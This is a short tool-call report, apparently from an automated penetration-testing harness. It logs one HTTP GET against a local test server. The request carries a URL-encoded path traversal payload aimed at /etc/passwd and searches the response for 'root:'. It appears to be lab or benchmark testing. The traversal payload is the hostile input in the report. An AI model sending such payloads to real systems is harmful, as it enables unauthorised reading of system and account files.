# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: page_case_mixed_bypass
- **Call ID**: 3ELj5LmUhrSe9jNRTxFymsCloIm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: page=..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/index.php)
[info] request packet (241 bytes):
GET /index.php?page=..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 110ns, connect: 165.797µs, server: 1.638461ms, total: 2.235292ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:241] saved to /home/djx/yakit-projects/temp/http-request-3190551125.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-4127080270.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
